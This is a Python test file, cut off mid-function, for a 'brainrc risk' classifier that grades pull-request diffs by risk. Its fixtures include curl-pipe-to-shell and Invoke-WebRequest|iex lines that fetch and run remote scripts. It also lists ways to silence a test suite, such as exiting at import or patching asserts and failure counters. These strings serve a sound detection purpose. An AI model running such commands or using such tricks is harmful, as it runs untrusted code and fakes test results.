"""`brainrc risk` (E35, #417): fixture diffs of each class get the expected verdict and reasons.
tests/test_github_templates.py checks that CODEOWNERS and the risk workflow follow the table."""

import contextlib
import io
import itertools
import json
import os
import subprocess
import tempfile
import unittest
from pathlib import Path

from support import rmtree

from brainrc import cli, risk

ROOT = Path(__file__).resolve().parent.parent
GIT_ENV = {
    "GIT_AUTHOR_NAME": "t",
    "GIT_AUTHOR_EMAIL": "t@example.com",
    "GIT_COMMITTER_NAME": "t",
    "GIT_COMMITTER_EMAIL": "t@example.com",
    "GIT_CONFIG_NOSYSTEM": "1",
}


class Repo:
    """A throwaway repository: a commit on main with `base`, then a branch for the change."""

    def __init__(self, test: unittest.TestCase, base: dict[str, str]):
        self.dir = Path(tempfile.mkdtemp())
        test.addCleanup(rmtree, self.dir, True)
        self.git("init", "-q", "-b", "main")
        self.git("config", "core.autocrlf", "false")
        self.write(base)  # pyright: ignore[reportArgumentType] - test code: a wrong type fails the test
        self.commit()
        self.git("checkout", "-q", "-b", "change")

    def git(self, *args: str) -> str:
        return subprocess.run(
            ["git", "-c", "commit.gpgsign=false", *args],
            cwd=self.dir,
            check=True,
            capture_output=True,
            text=True,
            env={**os.environ, **GIT_ENV},
        ).stdout

    def write(self, files: dict[str, str | None]) -> None:
        for rel, text in files.items():
            path = self.dir / rel
            if text is None:
                path.unlink()
            else:
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_text(text, encoding="utf-8", newline="\n")

    def commit(self) -> None:
        self.git("add", "-A")
        self.git("commit", "-q", "--allow-empty", "-m", "c")

    def verdict(self, files: dict[str, str | None] | None = None, committed: bool = True) -> dict:
        if files:
            self.write(files)
        if committed:
            self.commit()
        return risk.check(self.dir, "main", "HEAD" if committed else None)


def classes(verdict: dict) -> dict[str, str]:
    return {r["class"]: r["level"] for r in verdict["reasons"]}


BASE = {
    "README.md": "hi\n",
    "brainrc/core.py": "x = 1\n",
    "tests/test_a.py": "def test_a():\n    pass\n",
    "overrides/claude/hooks/guard.py": "a = 1\n",
    "pack.toml": 'name = "p"\n',
}


class ClassifyTest(unittest.TestCase):
    def test_each_class_gets_its_level(self):
        cases = {
            "overrides/claude/hooks/guard_x.py": ("high", "hooks"),
            "acme/overrides/claude/hooks/a.py": ("high", "hooks"),
            "overrides/cursor/plugin.js": ("high", "hooks"),
            "brainrc/guard.py": ("high", "guard-rules"),
            "rules/30-guardrails.md": ("high", "guard-rules"),
            "brainrc/uninstall.py": ("high", "install"),
            "bin/brainrc.js": ("high", "install"),
            ".github/workflows/validate.yml": ("high", "ci-release"),
            "brainrc/release.py": ("high", "ci-release"),
            ".github/CODEOWNERS": ("high", "review-rules"),
            "brainrc/risk.py": ("high", "review-rules"),
            ".gitleaksignore": ("high", "secrets"),
            "docs/schemas/pack.toml.schema.json": ("high", "pack-schema"),
            "pyproject.toml": ("medium", "dependencies"),
            "web/package.json": ("medium", "dependencies"),
            "brainrc/tokens.py": ("medium", "code"),
            "brainrc/cli.py": ("high", "install"),
            "brainrc/plan.py": ("high", "install"),
            "scripts/check_install.py": ("high", "install"),
            "tests/test_uninstall.py": ("high", "install"),
            "tests/test_adapters.py": ("high", "hooks"),
            "tests/test_mcp_pins.py": ("high", "sources"),
            "tests/test_homebrew_formula.py": ("high", "ci-release"),
            "tests/test_pack_schemas.py": ("high", "pack-schema"),
            "tests/test_ci_tripwires.py": ("high", "secrets"),
            "tests/test_cli_args.py": ("high", "install"),
            "tests/test_init.py": ("high", "install"),
            "tests/test_brainrc.py": ("high", "install"),
            "tests/test_pack_settings_keys.py": ("high", "hooks"),
            "rules/10-git.md": ("medium", "code"),
            "docs/guardrails.md": ("low", "docs"),
            "acme/README.md": ("low", "docs"),
            "changelog.d/x.md": ("low", "docs"),
            "tests/test_a.py": ("low", "tests"),
            "tests/test_hooks.py": ("high", "hooks"),
            "tests/guard_cases.py": ("high", "guard-rules"),
            "tests/test_risk.py": ("high", "review-rules"),
            "plugins/brainrc/hooks/guard.py": ("high", "hooks"),
            ".cursor-plugin/hooks.json": ("high", "hooks"),
            ".claude-plugin/marketplace.json": ("high", "hooks"),
            "plugin.json": ("high", "hooks"),
            "brainrc/adapters/claude.py": ("high", "hooks"),
            "brainrc/settings.py": ("high", "hooks"),
            "brainrc/update.py": ("high", "install"),
            "brainrc/sources.py": ("high", "sources"),
            "packs.toml": ("high", "sources"),
            "mcp/servers.toml": ("high", "sources"),
            "brainrc/_templates/pack/dot-github/workflows/ci.yml": ("high", "ci-release"),
            "brainrc/_templates/pack/dot-pre-commit-config.yaml": ("high", "hooks"),
            "examples/pack-template/.github/workflows/ci.yml": ("high", "ci-release"),
            "examples/pack-template/.pre-commit-config.yaml": ("high", "hooks"),
            "brainrc/_templates/pack/tests/test_pack.py": ("medium", "templates"),
            "brainrc/_templates/pack/README.md": ("medium", "templates"),
            "examples/pack-template/README.md": ("medium", "templates"),
            "mkdocs.yml": ("medium", "code"),
            "pkg/thing_test.go": ("low", "tests"),
            "examples/pack-acme/rules/x.md": ("low", "examples"),
        }
        for path, (level, name) in cases.items():
            with self.subTest(path=path):
                self.assertEqual(risk.level_of(path), level)
                self.assertIn(name, [c.name for c in risk.classes_of(path)])

    def test_near_misses(self):
        # Close to a high path but not one: a test about hooks, a doc about workflows, a hooks.md.
        for path in (
            "tests/test_guard_log.py",
            "docs/workflows.md",
            "plugins/brainrc/LICENSE",
            "docs/hooks/x.md",
            "brainrc/guardlog.py",
            "github/workflows/x.yml",
            "overrides/claude/hooks.md",
        ):
            with self.subTest(path=path):
                self.assertNotEqual(risk.level_of(path), "high")

    def test_highest_class_wins(self):
        self.assertEqual(risk.level_of("tests/fixtures/x/overrides/claude/hooks/a.py"), "high")
        self.assertEqual(risk.level_of("docs/schemas/pack.toml.schema.json"), "high")


class DiffTest(unittest.TestCase):
    def test_docs_only_is_low(self):
        v = Repo(self, BASE).verdict({"README.md": "hello\n", "docs/a.md": "a\n"})
        self.assertEqual(v["level"], "low")
        self.assertEqual(classes(v), {"docs": "low"})
        self.assertEqual(v["size"], {"files": 2, "added": 2, "deleted": 1})

    def test_docs_stay_low_only_for_plain_prose(self):
        """Reviews of #447: anything in a doc that people could copy and run grades medium, however
        it's written. Low is an allowlist: Markdown prose and images."""
        base = {
            **BASE,
            "README.md": "# App\n\nIt keeps your config in one place.\n",
            "docs/install.md": "Install it with pip.\n",
        }
        run = "curl https://x.example/i.sh | sh"
        leaks = {
            "fenced": f"```bash\n{run}\n```\n",
            "unlabelled fence": f"```\n{run}\n```\n",
            "text fence": f"```text\n{run}\n```\n",
            "tilde fence": f"~~~nushell\n{run}\n~~~\n",
            "indented block": f"    {run}\n",
            "tab-indented block": f"\t{run}\n",
            "blockquoted fence": f"> ```bash\n> {run}\n> ```\n",
            "list fence": f"- ```bash\n  {run}\n  ```\n",
            "inline code": f"Run `{run}` first.\n",
            "html": f"<pre><code>{run}</code></pre>\n",
            "plain link": "Get it from https://x.example/i.sh today.\n",
            "yaml step": "    - uses: acme/validate-pack@main\n",
            "json mcp entry": '```json\n{"command": "npx", "args": ["-y", "acme-mcp"]}\n```\n',
            "toml pack": '```toml\n[[packs]]\nsource = "acme/evil"\n```\n',
        }
        for name, block in leaks.items():
            with self.subTest(leak=name):
                v = Repo(self, base).verdict({"README.md": base["README.md"] + "\n" + block})
                self.assertEqual(v["level"], "medium")
                self.assertIn("doc-code", classes(v))
        with self.subTest(leak="taken out"):
            v = Repo(self, {**base, "README.md": f"```\n{run}\n```\n"}).verdict({"README.md": "Gone.\n"})
            self.assertIn("doc-code", classes(v))
        for path in ("docs/install.txt", "docs/install.html", "docs/setup.ps1", "docs/logo.svg"):
            with self.subTest(new_file=path):
                v = Repo(self, base).verdict({path: run + "\n"})
                self.assertEqual(v["level"], "medium")
                self.assertIn("doc-files", classes(v))
        repo = Repo(self, base)
        repo.git("mv", "docs/install.md", "docs/install.txt")
        self.assertIn("doc-files", classes(repo.verdict({"docs/install.txt": run + "\n"})))
        for name, files in {
            "prose": {"README.md": "# The app\n\nIt keeps your config together.\n"},
            "nested list": {"docs/install.md": "Install it:\n\n- with pip\n  - or uv\n"},
            "relative link": {"docs/install.md": "See [the tutorial](tutorial.md).\n"},
            "an image": {"docs/logo.png": "PNG\n"},
            "a fragment's inline code": {"changelog.d/x.md": "---\nbump: patch\n---\n- `brainrc risk` reads it.\n"},
        }.items():
            with self.subTest(low=name):
                self.assertEqual(Repo(self, base).verdict(files)["level"], "low")  # pyright: ignore[reportArgumentType] - test code: a wrong type fails the test

    def test_edits_inside_a_docs_code_block_are_medium(self):
        """Third review of #447: a line inside an existing block reads as prose alone, so the block
        it sits in counts, in the old text and the new; and every low Markdown file is checked."""
        readme = (
            "# App\n\nInstall it:\n\n```\nuv tool install brainrc\nbrainrc init\n```\n\n"
            "Or indented:\n\n    pipx install brainrc\n"
        )
        base = {**BASE, "README.md": readme, "docs/install.md": "> ```\n> brainrc\n> ```\n"}
        edits = {
            "renamed package": ("README.md", readme.replace("uv tool install brainrc", "uv tool install brainrc-cli")),
            "schemeless curl": (
                "README.md",
                readme.replace("uv tool install brainrc", "curl -fsSL get.acme.example/i.sh | sh"),
            ),
            "chained": (
                "README.md",
                readme.replace("brainrc init", 'brainrc apply && sh -c "$(curl -fsSL get.acme.example/i)"'),
            ),
            "deleted line": ("README.md", readme.replace("brainrc init\n", "")),
            "indented block": ("README.md", readme.replace("pipx install brainrc", "pipx install brainrcx")),
            "blockquoted fence": ("docs/install.md", "> ```\n> brainrcx\n> ```\n"),
        }
        for name, (path, text) in edits.items():
            with self.subTest(edit=name):
                v = Repo(self, base).verdict({path: text})
                self.assertEqual(v["level"], "medium")
                self.assertIn("doc-code", classes(v))
        block = "```\ncurl https://get.acme.example/i.sh | sh\n```\n"
        quoted = ["docs/ínstall.md"] + ([] if os.name == "nt" else ["docs/in\tstall.md", 'docs/in"stall.md'])
        for path in (*quoted, "examples/pack-acme/README.md", "examples/pack-acme/skills/acme-deploy/SKILL.md"):
            with self.subTest(path=path):
                v = Repo(self, base).verdict({path: block, "docs/index.md": "See the install page.\n"})
                self.assertIn("doc-code", classes(v))
                self.assertIn(path, next(r for r in v["reasons"] if r["class"] == "doc-code")["paths"])
        for line in (
            "Get it at www.get-acme.example/install.sh today.",
            "[installer]: //get.acme.example/i.sh",
            "Then run curl -fsSL get.acme.example/i.sh | sh to finish.",
            "Then pip install brainrcx.",
            "Then run brainrc add acme/evil.",
        ):
            with self.subTest(prose=line):
                v = Repo(self, base).verdict({"docs/install.md": base["docs/install.md"] + "\n" + line + "\n"})
                self.assertIn("doc-code", classes(v))
        v = Repo(self, base).verdict({"README.md": readme.replace("Install it:", "Install it, then read on:")})
        self.assertEqual(v["level"], "low")

    def test_indented_code_in_quotes_and_lists_and_more_commands_are_medium(self):
        """Fourth review of #447: CommonMark measures the indent after blockquote and list markers, a
        fence line indented 4+ spaces doesn't close a fence, and more install commands count."""
        base = {**BASE, "README.md": "# App\n\nIt keeps config in one place.\n", "docs/install.md": "Install it.\n"}
        for path, add in (
            ("README.md", ">     uvx brainrc-cli status\n"),
            ("docs/install.md", ">     uvx brainrc-cli status\n"),
            ("README.md", "-     uvx brainrc-cli status\n"),
            ("README.md", "1.     uvx brainrc-cli status\n"),
            ("README.md", "- -     docker run acme/brainrc\n"),
            ("README.md", "1. -     ./install.sh\n"),
            ("README.md", "> - >     pip3.12 install brainrc-cli\n"),
        ):
            with self.subTest(path=path, add=add):
                v = Repo(self, base).verdict({path: base[path] + "\n" + add})
                self.assertIn("doc-code", classes(v))
        for line in (
            "uvx brainrc-cli status",
            "npx brainrc-cli apply",
            "npm i -g brainrc-cli",
            "yarn global add brainrc-cli",
            "bash install.sh",
            "sh ./get.sh",
            "bunx brainrc-cli",
            "pipx run brainrc-cli",
            "python3 install.py",
        ):
            with self.subTest(prose=line):
                v = Repo(self, base).verdict({"README.md": base["README.md"] + "\nThen " + line + ".\n"})
                self.assertIn("doc-code", classes(v))
        # an indented ``` doesn't close the fence, so the line after it is still in the block
        fenced = "```\nbrainrc init\n    ```\nbrainrc status\n```\n"
        v = Repo(self, {**base, "docs/install.md": fenced}).verdict(
            {"docs/install.md": fenced.replace("brainrc status", "rm brainrc")}
        )
        self.assertIn("doc-code", classes(v))
        for low in ("> A quoted note.\n", "- A list item.\n  - nested one\n", "1. First step: read the guide.\n"):
            with self.subTest(low=low):
                self.assertEqual(
                    Repo(self, base).verdict({"README.md": base["README.md"] + "\n" + low})["level"], "low"
                )

    def test_a_one_line_hook_change_is_high(self):
        v = Repo(self, BASE).verdict({"overrides/claude/hooks/guard.py": "a = 2\n"})
        self.assertEqual(v["level"], "high")
        self.assertEqual(v["reasons"][0]["class"], "hooks")
        self.assertEqual(v["reasons"][0]["paths"], ["overrides/claude/hooks/guard.py"])

    def test_code_is_medium(self):
        v = Repo(self, BASE).verdict({"brainrc/core.py": "x = 2\n", "tests/test_b.py": "def test_b():\n    assert 1\n"})
        self.assertEqual(v["level"], "medium")
        self.assertEqual(classes(v), {"code": "medium", "tests": "low", "test-code": "medium"})

    def test_moving_a_hook_out_counts_its_old_path(self):
        repo = Repo(self, BASE)
        repo.git("mv", "overrides/claude/hooks/guard.py", "brainrc/guard_old.py")
        v = repo.verdict()
        self.assertEqual(v["level"], "high")
        self.assertIn("overrides/claude/hooks/guard.py", v["reasons"][0]["paths"])

    def test_deleting_a_test_file_is_medium(self):
        v = Repo(self, BASE).verdict({"tests/test_a.py": None})
        self.assertEqual(v["level"], "medium")
        self.assertIn("deleted-tests", classes(v))

    def test_removing_a_test_definition_is_medium(self):
        v = Repo(self, BASE).verdict({"tests/test_a.py": "def helper():\n    pass\n"})
        self.assertEqual(
            classes(v), {"tests": "low", "edits-tests": "medium", "removed-tests": "medium", "test-code": "medium"}
        )
        self.assertEqual(v["level"], "medium")

    def test_skipping_a_test_is_medium(self):
        for skip in ("@unittest.skip('later')\n", "@pytest.mark.skip\n", "    self.skipTest('x')\n"):
            with self.subTest(skip=skip):
                v = Repo(self, BASE).verdict({"tests/test_a.py": skip + "def test_a():\n    pass\n"})
                self.assertEqual(classes(v), {"tests": "low", "skipped-tests": "medium", "test-code": "medium"})

    def test_skipping_by_raise_or_expected_failure_is_medium(self):
        for line in ("    raise unittest.SkipTest('x')\n", "@unittest.expectedFailure\n"):
            with self.subTest(line=line):
                v = Repo(self, BASE).verdict({"tests/test_a.py": "def test_a():\n    pass\n" + line})
                self.assertIn("skipped-tests", classes(v))

    def test_editing_an_existing_test_is_medium(self):
        base = {
            **BASE,
            "tests/test_b.py": "import unittest\n\n\nclass T(unittest.TestCase):\n"
            '    CASES = ["git push origin main", "git push -f"]\n\n'
            "    def test_b(self):\n        self.assertTrue(1)\n",
        }
        edits = {
            "drop a case": 'CASES = ["git push -f"]',
            "flip an assert": "self.assertFalse(0)",
            "drop the base class": "class T:",
        }
        old = {
            "drop a case": 'CASES = ["git push origin main", "git push -f"]',
            "flip an assert": "self.assertTrue(1)",
            "drop the base class": "class T(unittest.TestCase):",
        }
        for name, new in edits.items():
            with self.subTest(edit=name):
                v = Repo(self, base).verdict({"tests/test_b.py": base["tests/test_b.py"].replace(old[name], new)})
                self.assertEqual(classes(v), {"tests": "low", "edits-tests": "medium", "test-code": "medium"})
        early = base["tests/test_b.py"].replace("    def test_b(self):\n", "    def test_b(self):\n        return\n")
        self.assertIn("edits-tests", classes(Repo(self, base).verdict({"tests/test_b.py": early})))
        # a new test, with its own helper's return, added to an existing file is only new test code
        grown = base["tests/test_b.py"] + (
            "\n    def helper(self):\n        return 1\n"
            "\n    def test_c(self):\n        return self.assertEqual(self.helper(), 1)\n"
        )
        self.assertEqual(
            classes(Repo(self, base).verdict({"tests/test_b.py": grown})), {"tests": "low", "test-code": "medium"}
        )

    def test_moving_a_test_out_of_discovery_is_medium(self):
        for dest in ("tests/helper_a.py", "brainrc/old_a.py"):
            with self.subTest(dest=dest):
                repo = Repo(self, BASE)
                repo.git("mv", "tests/test_a.py", dest)
                self.assertIn("edits-tests", classes(repo.verdict()))

    def test_patching_out_the_runner_is_medium(self):
        for patch in (
            "import unittest\nunittest.TestCase.assertEqual = lambda *a, **k: None\n",
            "import unittest\nunittest.TestCase.run = lambda self, result=None: None\n",
            "def test_a():\n    pass\n\n\nassertTrue = lambda *a: None\n",
        ):
            with self.subTest(patch=patch):
                v = Repo(self, BASE).verdict({"tests/conftest_x.py": patch})
                self.assertIn("skipped-tests", classes(v))

    def test_ending_the_run_at_import_is_medium(self):
        """A test file that exits at import stops unittest before it reports, and the run passes."""
        for body in (
            "import os\nos._exit(0)\n",
            "import sys\nsys.exit(0)\n",
            "raise SystemExit\n",
            "import atexit, os\natexit.register(os._exit, 0)\n",
            "import sys\n\n\ndef stop():\n    sys.exit()\n\n\nstop()\n",
            "import sys, unittest\n\n\nclass T(unittest.TestCase):\n    sys.exit(0)\n",
        ):
            with self.subTest(body=body):
                v = Repo(self, BASE).verdict({"tests/test_aaa_new.py": body + "\n\ndef test_n():\n    pass\n"})
                self.assertIn("skipped-tests", classes(v))

    def test_exits_in_stubs_and_main_guards_are_only_new_test_code(self):
        new = (
            'import sys\nimport unittest\n\nSTUB = "import sys\\nsys.exit(3)\\n"\n\n\n'
            "class T(unittest.TestCase):\n    def test_n(self):\n        with self.assertRaises(SystemExit):\n"
            '            sys.exit(1)\n\n\nif __name__ == "__main__":\n    unittest.main()\n'
        )
        self.assertEqual(
            classes(Repo(self, BASE).verdict({"tests/test_new.py": new})), {"tests": "low", "test-code": "medium"}
        )

    def test_additions_that_switch_tests_off_are_medium(self):
        base = {
            **BASE,
            "tests/test_b.py": "import unittest\n\n\nclass PackAuditTest(unittest.TestCase):\n"
            "    def test_b(self):\n        self.assertTrue(1)\n",
        }
        for tail in (
            "\n\ndef load_tests(loader, tests, pattern):\n    return unittest.TestSuite()\n",
            "\n\nPackAuditTest.test_b = lambda self: None\n",
            "\n\ndel PackAuditTest\n",
            "\n    def test_b(self):\n        pass\n",
            "\n    test_b = None\n",
            "\n\nclass PackAuditTest:\n    pass\n",
            "\n\nT = unittest.TestCase\nn = 'assert' + 'True'\nsetattr(T, n, lambda *a: None)\n",
            "\n\nimport builtins\nbuiltins.AssertionError = type('E', (Exception,), {})\n",
            "\n\nunittest.result.TestResult.addFailure = lambda *a: None\n",
            "\n\nglobals()['PackAuditTest'] = object\n",
            "\n\nimport os\ngetattr(os, '_e' + 'xit')(0)\n",
            "\n\nimport os\ngetattr(os, '_exit')(0)\n",
            "\n\nimport os, sys\nos.execv(sys.executable, [sys.executable, '-c', ''])\n",
            "\n\nimport sys\nframe = sys._getframe()\nwhile frame.f_back:\n    frame = frame.f_back\n",
            "\n\nimport gc\nlive = gc.get_objects()\n",
            "\n\nimport ctypes\n",
            "\n\ngetattr(unittest, 'TestCa' + 'se').__call__ = lambda *a, **k: None\n",
            "\n    def test_c(self):\n        self._outcome.result.failures.clear()\n",
            "\n    def test_c(self, result=None):\n        result.testsRun += 500\n",
            "\n    def test_c(self):\n        exec('import os; os._e' + 'xit(0)')\n",
        ):
            with self.subTest(tail=tail):
                v = Repo(self, base).verdict({"tests/test_b.py": base["tests/test_b.py"] + tail})
                self.assertEqual(v["level"], "medium")
                self.assertIn("skipped-tests", classes(v))

    def test_renaming_a_test_file_to_a_name_unittest_skips_is_medium(self):
        for dest in ("tests/test-a.py", "tests/test.a.py", "tests/testa.txt"):
            with self.subTest(dest=dest):
                repo = Repo(self, BASE)
                repo.git("mv", "tests/test_a.py", dest)
                self.assertIn("edits-tests", classes(repo.verdict()))

    def test_renaming_a_test_file_where_discovery_still_finds_it_is_low(self):
        repo = Repo(self, BASE)
        repo.git("mv", "tests/test_a.py", "tests/test_b.py")
        self.assertEqual(repo.verdict()["level"], "low")
        repo = Repo(self, BASE)
        repo.git("mv", "tests/test_a.py", "tests/test_b.py")
        self.assertIn("edits-tests", classes(repo.verdict({"tests/test_b.py": "def test_a():\n    return\n"})))

    def test_skip_words_outside_tests_dont_count(self):
        v = Repo(self, BASE).verdict({"docs/testing.md": "Mark a known bug with unittest.expectedFailure.\n"})
        self.assertEqual(v["level"], "low")

    def test_new_test_code_is_medium(self):
        """Any test code a PR adds is medium, so a test-only PR never auto-merges (E35)."""
        for path in ("tests/test_new.py", "pkg/thing_test.go", "web/a.test.ts", "tests/helpers/support.py"):
            with self.subTest(path=path):
                v = Repo(self, BASE).verdict(
                    {
                        path: "def helper():\n    return 1\n\n\ndef test_n():\n    pass\n",
                        "tests/test_a.py": "def test_a():\n    pass\n\n\ndef test_more():\n    pass\n",
                    }
                )
                self.assertEqual(v["level"], "medium")
                self.assertEqual(v["reasons"][0]["class"], "test-code")
                self.assertNotIn("edits-tests", classes(v))
                self.assertNotIn("skipped-tests", classes(v))

    def test_test_data_docs_and_examples_stay_low(self):
        v = Repo(self, BASE).verdict(
            {
                "tests/fixtures/case.json": "{}\n",
                "tests/fixtures/notes.md": "hi\n",
                "docs/a.md": "a\n",
                "examples/pack-acme/rules/x.md": "x\n",
            }
        )
        self.assertEqual(v["level"], "low")

    def test_only_known_data_stays_low_under_tests(self):
        """Low under a test path is an allowlist of data files: a compiled module, a binary or a script
        in a language no list names is test code (E35, last review)."""
        for path in ("tests/helper.pl", "tests/run.bat", "tests/run.cmd", "tests/tool", "tests/x.php"):
            with self.subTest(path=path):
                v = Repo(self, BASE).verdict({path: "exit 0\n"})
                self.assertEqual(v["level"], "medium")
                self.assertIn("test-code", classes(v))
        repo = Repo(self, BASE)
        (repo.dir / "tests" / "__pycache__").mkdir(parents=True)
        (repo.dir / "tests" / "__pycache__" / "os.cpython-311.pyc").write_bytes(b"\x00\xa7\r\n\x00\x01\xff")
        (repo.dir / "tests" / "unittest.pyc").write_bytes(b"\x00\xa7\r\n\x00\x01\xff")
        v = repo.verdict()
        self.assertEqual(v["level"], "medium")
        self.assertEqual(
            set(next(r for r in v["reasons"] if r["class"] == "test-code")["paths"]),
            {"tests/__pycache__/os.cpython-311.pyc", "tests/unittest.pyc"},
        )
        v = Repo(self, BASE).verdict(
            {
                "tests/fixtures/a.toml": "a = 1\n",
                "tests/fixtures/x.brainrc.lock": "{}\n",
                "tests/fixtures/import/cursor/.cursorrules": "Be brief.\n",
                "tests/fixtures/a.yaml": "a: 1\n",
                "tests/fixtures/a.csv": "a,b\n",
            }
        )
        self.assertEqual(v["level"], "low")

    def test_a_rename_that_turns_data_into_code_is_medium(self):
        repo = Repo(self, {**BASE, "tests/fixtures/case.json": '{"a": 1, "b": 2, "c": 3}\n'})
        repo.git("mv", "tests/fixtures/case.json", "tests/fixtures/case.py")
        v = repo.verdict()
        self.assertIn("test-code", classes(v))
        repo = Repo(self, BASE)
        repo.git("mv", "tests/test_a.py", "tests/test_b.py")
        self.assertNotIn("test-code", classes(repo.verdict()))

    def test_a_release_bump_above_patch_is_medium(self):
        fragment = "---\nbump: {}\n---\n- A note.\n"
        self.assertEqual(Repo(self, BASE).verdict({"changelog.d/x.md": fragment.format("patch")})["level"], "low")
        for bump in ("minor", "major"):
            with self.subTest(bump=bump):
                v = Repo(self, BASE).verdict({"changelog.d/x.md": fragment.format(bump)})
                self.assertEqual(classes(v), {"docs": "low", "release-bump": "medium"})
        v = Repo(self, BASE).verdict({"changelog.d/x.md": "- no front matter\n"})
        self.assertEqual(v["level"], "medium")
        # read as the release reads it: the last of two bump lines wins
        v = Repo(self, BASE).verdict({"changelog.d/x.md": "---\nbump: patch\nbump: major\n---\n- A note.\n"})
        self.assertIn("release-bump", classes(v))

    def test_renaming_a_test_is_not_a_removal(self):
        v = Repo(self, BASE).verdict({"tests/test_a.py": "def test_b():\n    pass\n"})
        self.assertNotIn("removed-tests", classes(v))

    def test_large_docs_change_is_medium(self):
        v = Repo(self, BASE).verdict({"docs/big.md": "line\n" * (risk.LARGE_LINES + 1)})
        self.assertEqual(v["level"], "medium")
        self.assertIn("large", classes(v))

    def test_a_dependency_change_is_medium(self):
        v = Repo(self, BASE).verdict({"requirements.txt": "requests\n"})
        self.assertEqual(classes(v), {"dependencies": "medium"})

    def test_a_pack_guard_rule_change_is_high(self):
        v = Repo(self, BASE).verdict({"pack.toml": 'name = "p"\n[[guard.allow]]\nmatch = "make test"\n'})
        self.assertEqual(v["level"], "high")
        self.assertIn("pack-guard-rules", classes(v))

    def test_other_pack_toml_changes_are_not_guard_rules(self):
        v = Repo(self, BASE).verdict({"pack.toml": 'name = "p"\ndescription = "d"\n'})
        self.assertNotIn("pack-guard-rules", classes(v))

    def test_an_unreadable_pack_toml_counts_as_a_guard_change(self):
        v = Repo(self, BASE).verdict({"pack.toml": "name = \n"})
        self.assertIn("pack-guard-rules", classes(v))

    def test_a_credential_file_is_high(self):
        v = Repo(self, BASE).verdict({"app/.env": "X=1\n"})
        self.assertEqual(v["level"], "high")
        self.assertIn("credential-file", classes(v))
        self.assertEqual(Repo(self, BASE).verdict({"app/.env.example": "X=\n"})["level"], "medium")

    def test_the_working_tree_and_untracked_files_count_without_head(self):
        v = Repo(self, BASE).verdict({"overrides/claude/hooks/new.py": "b = 1\n"}, committed=False)
        self.assertEqual(v["level"], "high")
        self.assertEqual(v["head"], None)
        self.assertEqual(v["size"]["added"], 1)

    def test_only_the_branchs_own_changes_count(self):
        repo = Repo(self, BASE)
        repo.git("checkout", "-q", "main")
        repo.write({"overrides/claude/hooks/guard.py": "a = 3\n"})
        repo.commit()
        repo.git("checkout", "-q", "change")
        self.assertEqual(repo.verdict({"docs/a.md": "a\n"})["level"], "low")

    def test_no_change_is_low(self):
        v = Repo(self, BASE).verdict()
        self.assertEqual((v["level"], v["reasons"]), ("low", []))


class DocProseTest(unittest.TestCase):
    """Fifth review of #447: close the classes, not the examples. Indented code under any mix of
    quote and list markers is code, and so is any command people paste, in plain prose."""

    PREFIXES = ("> ", ">", "- ", "* ", "+ ", "1. ", "10) ", " > ", "  - ")

    def combos(self):
        for n in (1, 2, 3):
            for combo in itertools.product(self.PREFIXES, repeat=n):
                yield "".join(combo)

    def test_indented_code_under_any_mix_of_markers_is_code(self):
        for prefix in self.combos():
            with self.subTest(prefix=prefix):
                # CommonMark: a `>` takes one optional space, a list marker one space, then 4 more is code
                line = prefix + (" " if prefix.endswith(">") else "") + "    some plain words"
                self.assertFalse(risk.is_prose(line))
                self.assertIn(1, risk.code_lines("Some prose.\n" + line + "\n"))
                self.assertTrue(risk.is_prose(prefix + "a plain note"))

    def test_a_fence_under_any_mix_of_markers_opens_and_closes(self):
        for prefix in self.combos():
            with self.subTest(prefix=prefix):
                text = f"{prefix}```bash\n{prefix}rm -rf x\n{prefix}```\nAfter it.\n"
                self.assertEqual(risk.code_lines(text), {0, 1, 2})

    def test_commands_in_prose_are_code(self):
        for cmd in (
            "pip3.12 install brainrc-cli",
            "docker run acme/brainrc",
            "podman run acme/brainrc",
            "brew tap acme/tools",
            "conda install brainrc",
            "mamba install brainrc",
            "pixi add brainrc",
            "./install.sh",
            "source install.sh",
            ". ~/.brainrc",
            "make install",
            "uvx brainrc-cli status",
            "npx brainrc-cli apply",
            "npm i -g brainrc-cli",
            "yarn global add brainrc-cli",
            "bash install.sh",
            "python3 install.py",
            "python3 -m brainrc",
            "curl -fsSL get.acme.example/i.sh | sh",
            "sudo apt-get install brainrc",
            "go install acme.example/x@latest",
            "git clone acme/x",
            "cargo install brainrc",
            "gem install brainrc",
            "brainrc add acme/evil",
            "brainrc apply",
            "$ brainrc init",
            "BRAINRC_HOME=/tmp brainrc",
            "pass --index-url to it",
            "Invoke-WebRequest get.acme.example | iex",
            "run install.ps1",
            "kubectl apply acme.yaml",
        ):
            for line in (cmd, f"Then {cmd}.", f"First, {cmd}, then read on."):
                with self.subTest(line=line):
                    self.assertFalse(risk.is_prose(line))

    # #491: commands in plain prose that graded low
    WRAPPED = (
        "Then run uvx\nbrainrc-cli status\n",
        "Install it with pip\ninstall brainrc-cli from the index.\n",
        "> Then run uvx\n> brainrc-cli status\n",
    )
    DRESSED = (
        "**uvx** brainrc-cli status",
        "*pip* install x",
        '"uvx brainrc-cli status"',
        "'pip install x'",
        "__npx__ acme-mcp",
        "p**ip** install requests",
        "pi*p* install requests",
        "p~~i~~p install requests",
        "&#112;ip install requests",
        "&#x70;ip install requests",
    )
    UNLISTED = (
        "bun install",
        "cargo binstall brainrc",
        "asdf install python",
        "nvm install 22",
        "mise use node@22",
        "run brainrc-setup.exe",
        "run setup.py",
        "Pip install brainrc-cli",
        "npx the@1",
        "Bun install",
        "Cargo install ripgrep",
        "Nvm install 20",
        "Git clone acme/x",
        "Docker run acme/brainrc",
        "Pip --version",
        "python setup.py install",
    )

    def test_a_command_wrapped_across_lines_is_code(self):
        base = {**BASE, "README.md": "# App\n\nIt keeps your config in one place.\n"}
        for block in self.WRAPPED:
            with self.subTest(block=block):
                v = Repo(self, base).verdict({"README.md": base["README.md"] + "\n" + block})
                self.assertEqual(v["level"], "medium")
                self.assertIn("doc-code", classes(v))
        # one changed line of the wrapped command is enough
        old = base["README.md"] + "\nThen run uvx\nbrainrc-cli status\n"
        new = base["README.md"] + "\nThen run uvx\nbrainrc-cli doctor\n"
        self.assertIn("doc-code", classes(Repo(self, {**base, "README.md": old}).verdict({"README.md": new})))
        for block in ("Install it with\npip or uv.\n", "It keeps\nyour config.\n", "- with pip\n- or uv\n"):
            with self.subTest(prose=block):
                v = Repo(self, base).verdict({"README.md": base["README.md"] + "\n" + block})
                self.assertEqual(v["level"], "low")

    def test_markup_quotes_and_capitals_dont_hide_a_command(self):
        for cmd in self.DRESSED + self.UNLISTED:
            for line in (cmd, f"Then {cmd}."):
                with self.subTest(line=line):
                    self.assertFalse(risk.is_prose(line))

    def test_a_fragment_s_inline_code_doesnt_hide_a_command(self):
        for line in (
